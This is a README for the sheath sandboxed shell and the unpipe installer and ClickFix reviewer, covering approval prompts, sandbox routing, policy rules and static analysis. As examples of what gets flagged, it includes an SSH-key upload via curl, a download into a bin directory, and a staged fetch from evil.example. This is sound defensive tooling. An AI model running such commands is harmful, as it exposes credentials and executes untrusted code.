# sheath

Run `cargo run` to start the REPL. The number in `sheath[0]> ` is the previous
exit status. Type `exit` or press Ctrl-D to leave.

**Sheath uses [nono](https://github.com/nolabs-ai/nono) by default for external commands.**
Plain builtins such as `pwd` and `cd` run directly in Sheath without a launcher.
Automatic reads skip Sheath's approval prompt. The selected sandbox sets
the actual permissions and may have its own prompts.
At a sandbox approval prompt, `y` uses the displayed sandbox. Only uppercase
`U` bypasses it.
Use trusted input only. Piped input can supply its own approval.

Press **Ctrl-X Ctrl-P** while editing to select a sandbox for this line.
Try these lines individually. Answer `n` to preview an operation without running it.

```sh
ls ~/Downloads | grep something
cat < Cargo.toml | grep name
echo hello >> /tmp/sheath.log
find . -exec echo {} \;
if false; then echo skipped; else echo selected; fi
```

## Preview a command without running it

From another shell, pass one quoted command string after `--`. Use single
quotes so the calling shell leaves substitutions and redirects untouched.

```sh
sheath analyze -- 'ls ~/Downloads | grep report > /tmp/files'
sheath analyze -- 'sudo pacman -S example'
sheath analyze -- 'npm install -g example'
```

Inside Sheath, use `analyze -- 'gzip -k report.txt'`. The standalone CLI
writes to stdout. The REPL uses its usual preview on stderr. Neither runs
the command, opens its redirects, downloads a URL or asks for approval.
Programs should pass `analyze`, `--` and the command as three separate
arguments without constructing a shell command string.

Simple pipelines use the active policy, PATH lookup and normal expansion
including filesystem globbing. A missing tool gets a name-based estimate.
Compound commands and unsupported expansions fall back to Unpipe's symbolic
analysis with embedded rules. A successful exit indicates a completed
review. It provides no guarantee of safety.

Run `scripts/package.sh sheath` to build a native archive with a SHA-256
checksum in `target/dist/`. The **Package Sheath** GitHub Actions workflow
builds macOS and Linux archives manually or on `sheath-v*` tags.

### Information flow

Review these quoted commands without running the pipeline or download.

```sh
sheath analyze -- 'cat ~/.ssh/id_ed25519_example | curl -T - https://example.org'
printf '%s\n' 'curl https://example.org/tool > ~/.local/bin/tool' | unpipe -
```

The first reports a critical confidentiality violation because the upload
consumes SSH data. The second reports a critical integrity violation because
downloaded bytes lack installation assurance. Both reviews use the same
[flow policy](INFORMATION_FLOW.md#implemented-today). A displayed `DENY`
describes a policy conflict only. Launch and approval behavior is unchanged.

### Machine-readable review

```sh
sheath analyze --json -- 'cat /tmp/input >> /tmp/out'
printf '%s\n' 'cat /tmp/input >> /tmp/out' | unpipe --json -
unpipe --json --clipboard
```

Inside Sheath, use `analyze --json -- 'command'`. Each successful JSON review
writes one object to stdout without colors, approval prompts or diff prompts.
Explicit Unpipe file and URL reviews still update their local review history.
Stdin reviews do not. A failed invocation writes a diagnostic to stderr.

Read [the version 1 example](../tests/fixtures/review-v1.json) alongside the
[field descriptions](UNIFIED_ANALYSIS.md#version-1-report). Check
`incomplete` and each operation's `uncertainty` even when the process succeeds.
JSON omits raw argument lists, payload previews and request bodies. It includes
tool names, affected paths and known hosts, so treat reports as private.

Both text reviews include an overall risk rating, escaped evidence and an
inventory. Critical shell and assembly warnings appear above and below
the review. JSON exposes safe risk reasons in `evidence`. Top-level concrete
commands also have an `identity` object unless the stage is redacted. Check
`origin` and `confidence` before relying on a basename. For example, a local
`./cat` can have very different behavior from the system utility.

For malformed input, `sheath analyze` exits with status 2. Unpipe can still
return an incomplete script review. Compare `mode` before comparing paths
or treating a command name as resolved.

## Review an installer with unpipe

### Standalone executable

Install only Unpipe from the repository root on macOS or Linux. It runs
outside Sheath and needs neither the Sheath executable nor a sandbox launcher.

```sh
cargo install --locked --path . --bin unpipe
unpipe --clipboard
cat payload.txt | unpipe
unpipe --inventory < payload.txt
unpipe ./installer.sh
unpipe --os linux --arch x86_64 --inventory ./installer.sh
unpipe https://claude.ai/install.sh
```

See [ClickFix protection](CLICKFIX.md) for the warning signs, current limits
and regression cases for obfuscated commands.

Use `--os` and `--arch` independently or together to review another platform.
The defaults come from the running binary. For example, `--os linux --arch aarch64`
makes simple `uname` and `uname -s` probes return `Linux` and `uname -m` return
`aarch64`. Use `darwin` and `arm64` for Apple Silicon. Architecture names are
literal, so `x86` and `x86_64` select different values. These per-review settings
apply to text and JSON analysis, including in the REPL. They do not simulate
installed utilities, distribution files, or the target filesystem.

For a suspicious clipboard prompt, type `unpipe --clipboard` yourself.
**Never paste the untrusted text into a shell.** Unpipe reads the clipboard
once using macOS `pbpaste`, Wayland `wl-paste` or X11 `xclip`/`xsel` in
`/usr/bin`. Sheath also supports `unpipe --clipboard` directly.

- The standalone executable reads piped stdin by default. Use `unpipe -`
  for explicit stdin. Only pipe from a trusted producer. Your shell runs
  the command on the left of the pipe before Unpipe can review its output.
- Clipboard and stdin are UTF-8 script text up to 1 MiB. Unpipe never
  caches these inputs. Reviews of clipboard, stdin and local files are
  offline by default. Supplying a URL as the source downloads the script.
  Reports may contain sensitive text.
- Reports go to stdout. Cache history and errors go to stderr. Exit status
  0 means the review completed, **even for CRITICAL findings**. Status 1
  indicates a review error and 2 indicates invalid usage.

Run `scripts/package-unpipe.sh` from the repository root to create a native
archive and SHA-256 checksum under `target/dist/`. The **Package Unpipe**
GitHub Actions workflow builds macOS and Linux artifacts on manual runs or
`unpipe-v*` tags. Extract the archive and place the single `unpipe` executable
in a directory on your PATH.

### Resolve runtime values

**Use `--resolve-value` for an offline review.** Options can go before or after
the single script source. Repeat the flag for different variables. Use `-- FILE`
at the end for a filename starting with a dash.

```sh
unpipe reference/install-scripts/claude-install.sh --resolve-value version=2.1.358
unpipe --resolve-value channel=stable ./installer.sh --resolve-value arch=arm64
```

On Darwin arm64, the first example shows these URLs without contacting either endpoint.

```text
https://downloads.claude.ai/claude-code-releases/2.1.358/manifest.json
https://downloads.claude.ai/claude-code-releases/2.1.358/darwin-arm64/claude
```

- `--resolve-value NAME=VALUE` supplies literal text for unresolved named
  variables and assignments, including non-network values. Known literals
  and sensitive values are preserved. Use shell variable names and 1–1024
  printable ASCII bytes. Quote the entire argument if needed. Duplicate
  names are rejected. Avoid secrets in command history, process lists and reports.
- `--resolve-url HTTPS_URL` authorizes one GET for an exact matching captured
  curl assignment. Repeat for up to eight distinct URLs. Duplicate URLs
  are fetched at most once. A manual value takes priority for that variable.

The analyzer keeps runtime provenance for both kinds of input. Samples help
display paths and commands but cannot establish trust or eliminate uncertain
branches. A warning suggests the variable name when unpipe can trace the
assignment. A URL suggestion identifies a possible request, **not a safety
recommendation**. Use `--resolve-value` first for URLs containing placeholders.

### Network resolution and tracking risks

**Leave URL resolution off for ClickFix prompts and unfamiliar installers.**
Review local bytes first. Independently verify each endpoint before authorizing
it. Never paste an approval flag supplied by the installer. This example sends
a network request if the installer contains the matching assignment.

```sh
unpipe reference/install-scripts/claude-install.sh \
  --resolve-url https://downloads.claude.ai/claude-code-releases/latest
```

1. Unpipe looks for a simple curl whose output flows into an assignment such
   as `version=$(curl -fsSL "$base/latest")`. Helper functions can return the
   same output. Filters, uploads, custom headers and file outputs are
   ineligible. The analyzer can consider conditional or untaken branches.
2. After each successful sample, unpipe checks the remaining approvals again.
   A derived URL is eligible only if it exactly matches another explicitly
   supplied URL. Flag order does not need to follow dependency order.
   The example above never fetches the manifest or binary.
3. Approvals require a canonical HTTPS domain on the default port. IP
   literals, credentials, query strings, fragments and percent escapes are
   rejected. The resolver selects one public IPv4 address, pins it for the
   connection and checks TLS against the hostname. IPv6-only hosts are unsupported.
4. Each lookup has an eight-second timeout. The client disables redirects,
   retries and proxies and sends no script headers, credentials or cookies.
   Only HTTP 200 with a single token up to 256 bytes including an optional
   final LF or CRLF is accepted. Tokens start with an ASCII letter or digit
   and can also contain periods, underscores, plus signs and hyphens.
   JSON, multiline responses and shell code are unsupported.
5. Failed or unmatched approvals leave symbolic values in place. Diagnostics
   go to stderr. The resolver never caches responses. These flags apply to
   one explicit review in standalone unpipe or the REPL. Automatic pipe
   interception and `sheath analyze` never enable them. Supplying a URL
   as the script source still downloads that script separately.

A ClickFix script could capture a unique identifier from
`https://evil.example/generate-id` and interpolate it into
`https://evil.example/generate-payload?id=${UNIQUE_ID}`. The second URL has
a forbidden query string. Even a path-based variant needs its own exact
approval. **The first request alone can identify a victim** through the IP
address, timing, DNS lookup or a personalized path, even if the response is
rejected. A valid version string can encode an identifier. A server can also
return different answers during review and installation.

The resolver uses the reviewer's actual network regardless of `--os` and
`--arch`. Public IP filtering cannot detect every internal route or prevent
side effects at public endpoints. Keep resolution off where direct egress is
inappropriate. See the [OWASP SSRF prevention guidance](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
and [IANA special-purpose IPv4 registry](https://www.iana.org/assignments/iana-ipv4-special-registry/iana-ipv4-special-registry.xhtml).

### Inside Sheath

```sh
unpipe https://claude.ai/install.sh
unpipe --inventory ./installer.sh
```

Sheath intercepts `curl -fsSL https://claude.ai/install.sh | sh` before
launching either command, even with Unsandboxed selected. It downloads the
script for **review only**. The intercepted pipeline returns status 126
after review. Use standalone `unpipe` for an ordinary review command.

- Sheath recognizes direct pipes to common shells and wrappers such as
  `sudo sh` and `env bash`. Other producers, additional stages, redirects
  and unsupported curl flags stop with a warning. Review the URL or file
  directly. This check cannot identify every alias, wrapper or interpreter.
- The reviewer uses an in-process HTTPS GET with up to five redirects, a
  30-second timeout and a 1 MiB limit. It ignores curl configuration and
  does not send user-supplied headers. Quote URLs containing shell syntax.
  Local reviews require a regular UTF-8 file outside protected paths.
- The most recent source and SHA-1 for each URL or local path live in
  `~/.cache/sheath/unpipe/`. These private files contain plaintext.
  Sheath compares the actual bytes. A matching SHA-1 provides no assurance
  of authenticity. On first review in a terminal, type `y` to see the numbered script.
  On change, type `y` for a unified diff or Enter to skip.
  The baseline is the last review, regardless of whether the script ran elsewhere.
- The report separates script messages from possible actions. Brush parses
  the script without running it. The analyzer follows function calls, tracks
  working directories and uses host information for simple `uname` probes.
  It follows simple `return` paths and named `EXIT` cleanup functions, expands
  string-only `printf` formats and tracks global and local variables. Common
  `fold`, `awk`, `jq` and `sed` filters feed later actions. Programs with
  possible shell or file effects stay visible for review. The report shows
  archive extraction, copies, moves and symlink targets.
  It tracks `shift`, `dirname`, `basename` and symbolic `mktemp -d` paths such
  as `$UNPIPE_TMP/tmp1` without creating directories. Read-only `date`,
  `stat`, `find`, `ps` and `kill -0` probes stay out of the action list.
  Clock changes, signals, destructive searches and redirects stay visible.
  `⟦name⟧` marks a runtime value. Checksum comparisons show the inferred
  origins of the expected value and file when available. No payloads are
  fetched or verified. Counts describe possible actions, including unresolved
  branches. The inventory counts each executed path once. An `execute*` row
  marks a file written before at least one invocation. A plain `execute` row
  has no observed prior write. Neither implies the program actually ran.
  `chmod +x` alone does not count as execution. Use `--inventory` to list
  other inferred paths. Complex expressions,
  loops and dynamic code can hide behavior. A low rating cannot guarantee safety.
- Unpipe tracks how values reach a command name or shell code such as
  `sh -c`. Numeric escapes or output from decoders such as `xxd -r` and
  `base64 -d` in those positions trigger **CRITICAL**. Both reviewers can
  recover small literal streams through standard Base64, plain reverse hex,
  gzip and zstd in process. Unknown input, unsupported formats and failed
  recovery stay symbolic. See the [recovery limits](CLICKFIX.md#preserve-the-transformation-chain).
- A `sensitive_upload` finding means a modeled upload consumes a sensitive
  file or data derived from one. The report identifies the request host
  when known. A POST alone provides no evidence that private data was sent.
- Unpipe also flags command names built from three or more joined fragments
  or three or more assignment layers. The depth heuristic excludes paths.
  Short package-manager aliases retain the underlying action's risk.
  Printing a value alone does not trigger a critical assembly warning.
  Numeric escapes in data rate **MEDIUM**. ANSI color and style sequences
  are exempt from that warning and still display with escaped controls.
- Each flagged pipeline gets one numbered finding with the original assignment
  or invocation followed by its reconstructed stages in order. A stage marked
  `[conditional]` depends on control flow or unresolved values such as `⟦name⟧`.
- Unpipe marks pipelines into shells such as `zsh` as **CRITICAL**. It shows
  a bounded, escaped preview of the input assembled by `printf`, including
  `%s`, `%b`, octal, hex and Unicode escapes. Partial previews mark unresolved
  variables. When the bytes depend on runtime output, the report shows the
  producer and any known source. Unpipe never runs the reconstructed text.
- Green, yellow and red labels indicate increasing risk. Unpipe repeats alerts
  at the top and bottom of the report for shell pipes, obfuscated commands
  and hidden or control characters, including those in comments. Obfuscated
  commands also trigger a final instruction to avoid running the script.
  Untrusted characters are escaped before coloring. Set `NO_COLOR=1` or
  redirect stderr for plain text.

## Editing and shortcuts

| Input | Action |
|---|---|
| `cd`, `cd ..`, `cd -` | Go home, go up one directory, or switch to the previous directory and print it. |
| `~+`, `~-`, `$?` | Expand the current directory, previous directory, or last exit status. |
| `!!` | Repeat the last recorded command through normal permission review. |
| Tab, Right Arrow | Complete a path or command, or accept the gray history suggestion at the end of the line. |
| Ctrl-P/N, Ctrl-R, Ctrl-B/F, Ctrl-L | Browse history, search history, move the cursor, or clear the screen. |

A green first word indicates a builtin or executable. Red means lookup
failed. Colors indicate availability only. The permission preview still
determines whether approval is needed.

Interactive commands are saved immediately to `~/.sheath_history` (up to
5,000 entries). Start a line with a space to keep it out of history.
Approval responses, commands starting with `export`, and consecutive duplicates
are excluded. Other commands, including cancelled ones, can contain secrets.

To customize the prompt, set `ps1` at the top of `~/.config/sheath/config.toml`,
before any section headings. An exported `PS1` takes precedence.

```toml
ps1 = '\[\e[36m\]\u@\h \w\[\e[0m\] sheath[$?]> '
```

This shows the user, short hostname and directory in cyan, followed by
the previous exit status. Use `\H` for the full hostname and `\W` for just
the directory name. Other supported escapes include `\s`, `\n`, `\$` and
ANSI styles like `\e[1;32m`. Prompt text never runs shell commands.

## Reviewing a command

Sheath prints the preview on stderr, between horizontal rules. It uses cyan
for command origins, green for reads and yellow for operations requiring
review. Setting `NO_COLOR` or redirecting stderr disables preview colors.

Sheath checks each stage independently. If any stage needs approval, one
prompt covers the pipeline.

1. Any matching `prompt = "always"` forces review. The bundled rules use it
   for `rm`, `unlink`, `xargs`, the `find` execution actions and tools such as
   `kill`, `mktemp`, `fold` and `jq`. A decoded child's mandatory prompt
   also applies to its wrapper.
2. For sandboxed execution, a matching per-tool `sandbox` skips review for writes,
   redirects and sensitive inputs. Rules match executable names, so this
   also applies to an untrusted executable with the same name.
3. Otherwise only recognized, trusted reads without sensitive inputs run
   automatically. A global default or picker choice alone grants no approval.

| Input | Result |
|---|---|
| Enter, `n`, `no` or unrecognized input | Cancel with status 130 |
| `y` | Run as previewed, either in the sandbox or directly in Sheath |
| `U` | Run unsandboxed in the current session |

Case matters. Lowercase `u` and uppercase `Y` cancel. A missing executable
stops the pipeline with status 127.

- Builtins include `cd`, `pwd`, `echo`, `true`, `false`, `which`, `command` and
  `export NAME=value`. They implement a subset of Bash options.
- An explicit path such as `/bin/echo` bypasses builtin lookup. Both PATH and
  explicit binaries are classified as system, user or untrusted. Untrusted
  executables always trigger a warning and confirmation.
- Wrappers such as `env` and `find -exec` can launch children. Interpreters such
  as `python3` can execute scripts. The preview includes inferred effects of
  recognizable child commands. Interpreters remain opaque. Use `unpipe`
  to review a shell script separately.

Common reads include `df -h`, `man ls`, `less` with a file or stdin, and
`find src -name '*.rs'`. Quote patterns to pass them literally. Search
actions that execute commands, delete files, or write output files prompt.
Ordinary inline `sed` and `awk` filters run automatically. In-place editing
such as `sed -i '' 's/x/y/g' file` or GNU awk's `-i inplace` prompts.
These rules estimate effects from arguments. They cannot prove that a
script is read-only and do not add support for flags absent from the utility.

## Choosing the sandbox

Install nono in a trusted directory on PATH. Use `nono profile list` to check
available profiles. The bundled Git rule assumes you have a profile named
`git`. For example, `git status` uses this command.

```sh
nono run --silent -p git --allow-cwd -- git status
```

Every Sheath-generated nono launch includes `--allow-cwd`, including pipelines and
one-time selections. This grants access to the working directory.

You can also type `nono` commands directly. Sheath runs a trusted standalone
`nono` launcher without an outer sandbox or extra flags. Only an explicit
`prompt = "always"` asks for confirmation. The inner program is governed by
nono, so Sheath's per-tool approval rules do not apply to it. Sheath rejects
outer pipes and redirects on manual launches to avoid running them outside
the sandbox. Use the regular picker with **Enter** for those commands.

If nono returns 127, Sheath reports the failure and preserves status 127.
A child returning 127 can produce the same diagnostic.

**Ctrl-X Ctrl-P** opens the picker without executing the line. Use **↑/↓**
to move and **Enter** to apply the highlighted choice.

1. **Default** uses your configured rules.
2. **nono** with an empty field uses `nono run --silent --allow-cwd` with
   nono's default profile. To override it, type `-p myprofile --read "/some path"`
   while nono is selected. Quoted values stay together. Variables and shell
   commands aren't expanded. Omit the final `--` and program.
3. **Seatbelt** selects the built-in macOS fallback.
4. **Unsandboxed** runs this line with your full user privileges. Press **↑**
   from Default to reach it. The prompt shows `[UNSANDBOXED]` until submission.
   Commands that require review need uppercase `U` to proceed. A configured
   sandbox cannot waive that review when running unsandboxed.

Press **Ctrl-T** in the picker to replace a simple command with an editable
`nono run` command. **Default** uses the configured nono profile and **nono**
uses the flags in the picker. For example, starting from `git status` with
**Default** selected inserts the Git command above. Nothing runs until you
submit it. An empty buffer inserts just the prefix. Once submitted, the
entire line, including inserted flags, can be saved in history.

Ctrl-C cancels the menu. The original cursor position is restored. The
choice applies to one submitted line, including its pipelines and conditional
branches. Recalling a command from history uses the configured rules again.
Applying a choice with Enter keeps menu responses out of history. Treat launcher arguments as trusted
configuration because they can grant access and are visible to other processes.

### Profile routing

Put overrides in `~/.config/sheath/config.toml`. This example sets a default
profile and gives Git its own profile.

```toml
default_sandbox = { type = "nono", profile = "default", args = ["--block-net"] }

[[when]]
tool = "git"
sandbox = { type = "nono", profile = "git" }
```

A route replaces the configured default profile and extra flags. You can also specify
`{ type = "seatbelt" }`. The first matching sandbox and capability rules
are selected independently. `tool` accepts a name or list. A one-time menu
choice overrides routing for the whole line. Approval rules still apply.
To require review for Git, add `prompt = "always"` to its rule or put it
in a separate `[[when]]` with `tool = "git"`.

Pipelines containing only builtins and no redirects run directly in Brush,
even when a sandbox is selected. Standalone `cd` and approved `export`
changes persist in the session. A tool sandbox rule cannot skip approval
for a local builtin. `command -v` and `command -V` are local lookups.

Simple external commands use separate argv entries after `--`. Redirects,
mixed or external pipelines, `command` wrappers and external conditional
tests launch a Sheath worker inside
the chosen sandbox. A local socket on inherited descriptor 3 carries the
reviewed syntax tree, leaving stdin available to the command. The worker
opens redirects and starts every pipeline stage. The launcher must preserve
that descriptor and permit the worker executable. If stages request different
profiles, Sheath stops until you select one sandbox for the whole pipeline.
A successful redirected standalone `cd` also updates the parent directory.

### Fallback behavior

On macOS, when nono is absent from PATH and no explicit route was requested,
Sheath announces the fallback and uses `/usr/bin/sandbox-exec`. Explicit
nono selections and named profiles require nono. Unknown profiles, untrusted
launchers and execution failures never trigger a retry under another sandbox.

Only Seatbelt uses the `[sandbox]` filesystem lists below for enforcement.
It allows operations by default, including network access. `deny_read_write`
blocks file reads and writes, while `deny_write` blocks writes only. Entries
cover the named path and descendants. Configure actual nono permissions
in nono profiles. Sheath does not translate capability guesses into grants.

## Editing the policy

Sheath embeds [the default policy](../policies/default.toml) and reads optional
[personal settings](../policies/config.example.toml) from
`~/.config/sheath/config.toml` at startup. Use this example to extend the defaults.

```toml
user_dirs = ["~/.cargo/bin"]

[sandbox]
deny_read_write = ["~/Private"]
deny_write = ["~/Projects/archive"]
```

Lists extend the defaults. User rules come first, and a user role with an
existing name replaces that role. A trusted directory identifies the origin
of an executable. Without a tool sandbox, unknown tools and same-directory aliases such as
rustup proxies require review. A sandbox read denial also marks the path
as protected during review. The Seatbelt fallback protects Sheath's own
config directory against writes.

`SHEATH_POLICY=/path/to/profile.toml` selects a full replacement and skips
the user overlay. Older replacement profiles without sandbox lists inherit
the built-in sandbox. Invalid TOML stops startup. Only load trusted profiles.

Put specific flags before general rules. Each capability rule selects
one named role or a direct capability list.
For example, this rule gives a tool the existing read role, skips a search
pattern, and treats subsequent operands as paths.

```toml
[[when]]
tool = ["mygrep"]
role = "read"
flags = "in"
skip = 1
```

| Setting | Meaning |
|---|---|
| `system_dirs`, `user_dirs` | Exact trusted executable directories. Symlinks leaving the directory require review unless a user link resolves under `user_link_roots`, such as Homebrew's Cellar. |
| `protected`, `safe_env` | Direct access under a protected path prompts even for reads. Expanding an unlisted variable prompts and hides argument and target values in the preview. |
| `any_arg`, `first_only` | Match exact arguments, optionally just the first one. |
| `flags`, `long_flags` | Short flag letters and long options. List short flags taking arguments in `value_flags`. Use `syntax` for specialized decoding. With a specialized decoder, `flags` can also limit automatic approval, as for `stat` and `date`. |
| `skip`, `default_path`, `destination` | Skip leading operands, infer a missing path, or apply separate capabilities to the last operand. |

Use `read_meta` for metadata, `read_dir` for listings and `read_file` for file
contents. `write_file` includes creation or truncation, `append_file` describes
append intent, and `delete_file` describes removal. Directories use `create_dir`
and `delete_dir`. Other capabilities are `network`, `run_command`, `run_script`,
`signal`, `set_clock` and `set_env`.

Both analyzers flag changes under `/bin`, `/sbin`, `/usr/bin`, `/usr/sbin`,
`/lib`, `/usr/lib`, `/usr/local/bin` and `/opt/homebrew` as
`write_system_bin`. Changes under `~/.local/bin` get `write_user_bin`.
These destination checks are independent of executable trust. Sheath checks
resolved paths as well. Unpipe uses symbolic paths without opening files.

### Package managers and archives

| Default scope | Examples | Binary capabilities |
|---|---|---|
| System | Installs using apt, apt-get, dnf, yum, pacman, dpkg, zypper, brew, pkg, apk or rpm | `write_system_bin` |
| Configuration-dependent | `npm install -g`, `pip install` | Possible `write_system_bin` or `write_user_bin` |
| User | `pip install --user`, `uv tool install`, `cargo install` | `write_user_bin` |
| Workspace | `npm install`, `uv pip install`, `uv sync`, `cargo add/check/run/build` | No binary-directory capability inferred from scope |
| Query | `dpkg -s`, `pacman -Qi`, `apt search` | No binary-directory capability |

These defaults do not inspect manager configuration or run package tools.
Hooks and build scripts can have additional effects. Explicit destination
overrides can leave scope unknown.

The archive and compression decoders cover `tar`, `xz`, `zstd`, `zip`, `unzip`, `gzip`, `gunzip`, `bzip2`,
`bunzip2` and `zcat`. They track archive destinations, stream output and
input removal. For example, `gzip file` normally removes the input,
`gzip -k file` keeps it and `gzip -c file` writes to stdout. Both modes
infer extraction directories without reading archive contents.

These rules describe likely operations. They cannot verify executable identity,
prevent files changing after review, discover every implicit or recursive access,
or filter the environment inherited by programs. Command output, errors, history
and executable names can still reveal sensitive information.

## Shared command analysis

See the [unified analysis design](UNIFIED_ANALYSIS.md) for the shared architecture. Each
effect records a capability, a target and whether the effect is inferred or
possible. A finding explains the risk separately. For example, copying a file
to `~/.ssh/authorized_keys` requests a write and raises a high-severity
persistence finding. Printing the same path alone requests no file access.

The detectors check credentials, startup files, service registration, hidden
characters, command assembly, shell pipes, downloaded code, binary-directory
changes and package operations. They use the facts available to each evaluator.
Executing a file written earlier in the reviewed input raises a **CRITICAL**
finding, even when the content was created locally. The same severity applies
when unresolved input supplies inline code. A literal command such as
`sh -c 'echo hello'` remains **HIGH** in the absence of other findings.
See [write and execution examples](CLICKFIX.md#4-locally-generated-code-is-executed--cf-13). These observations do not grant
permissions or replace Sheath's separate checks before execution. Local policy
can change the permission list while built-in security findings stay visible.

[`analysis::analyze`](../src/analysis/mod.rs) interprets one command at a time.
It takes immutable rules and a borrowed `Call`. The REPL passes concrete
arguments. Unpipe passes the display text of each argument alongside a
symbolic flag. No decoder consults the environment, resolves paths or runs
a command. The result contains the role, capability and target pairs, a
value operation, nested commands and reasons for uncertainty. A known
string operation can have zero effects. An unknown tool carries an explicit
reason. Stdin, an absent target and a default directory are distinct.

- [The REPL](../src/plan.rs) freezes expanded argv. [Policy](../src/policy.rs)
  applies user rules first, resolves protected paths and collects child
  permissions. Routing and mandatory approval match independently.
- [Unpipe](../src/analysis/review/flow.rs) uses only the embedded command
  definitions. Local approval preferences cannot hide script effects.
  Its walker manages functions, branches, symbolic paths, host observations
  and the origins of data. Checksum comparisons describe the script's intent.
- Each walker handles pipes and redirects separately. The narrow HTTPS
  allowlist for intercepted `curl | sh` pipelines remains an independent
  check before any download. Nested decoding stops after six child levels.
  Shared decoders cover file metadata (`modify_meta`), links, installation,
  archive extraction, verification attempts, interpreter arguments,
  `ldd`, `lsof`, file locks and service changes (`configure_service`). Unpipe models shell control flow and
  locks. Runtime downloads, compressed streams and complex inline code can
  remain unresolved. No model grants permission to run a command.

### Adding a command

1. Add a capability or role rule in [the default policy](../policies/default.toml).
   Use `flags`, `value_flags`, `skip`, `default_path` and `destination` for
   ordinary file operands. Both callers consume those effects.
2. For complex arguments, add a [`Syntax`](../src/analysis/operands.rs) variant
   and a pure decoder in `src/analysis/`. Keep known effects when recording
   uncertainty. Use an `Op` when the result changes symbolic state or data.
3. Interpret new value operations in [the shared value evaluator](../src/analysis/review/flow/posix.rs).
   Keep option parsing in the shared decoder. Add [effect tests](../src/analysis/tests.rs)
   and exercise both permission prompts and installer reports in `tests/`.

## Shell subset

One line accepts a foreground pipeline with `<` on the first stage and `>` or
`>>` on the last. Single-line `if`/`elif`/`else`/`fi` accepts one pipeline per
condition and branch. Sheath reviews only the selected branch. Declining a
condition cancels the statement.

Brush expands `~`, `~/dir`, `$NAME` and `${NAME}` before review. Double quotes
preserve spaces and single quotes keep text literal. Redirects must expand
to one path.

Unquoted `*` matches filenames, as in `ls *.rs` or `cat src/*.rs`. A leading
dot must be matched explicitly. An unmatched pattern stays literal. Quote
patterns for tools that interpret them directly, as in `find . -name '*.rs'`.

Sheath lists matching names in the shell before sandbox startup and permission
review. Each match becomes one argument, even when it contains spaces. The
worker receives the reviewed names without repeating the glob.

Command substitution, arithmetic, background jobs and general command lists
remain unsupported.

Run `cargo test` for policy and REPL tests. To test live Seatbelt enforcement
in a macOS terminal that permits `sandbox_apply`, run
`cargo test --test repl seatbelt_allows_normal_output -- --ignored`.
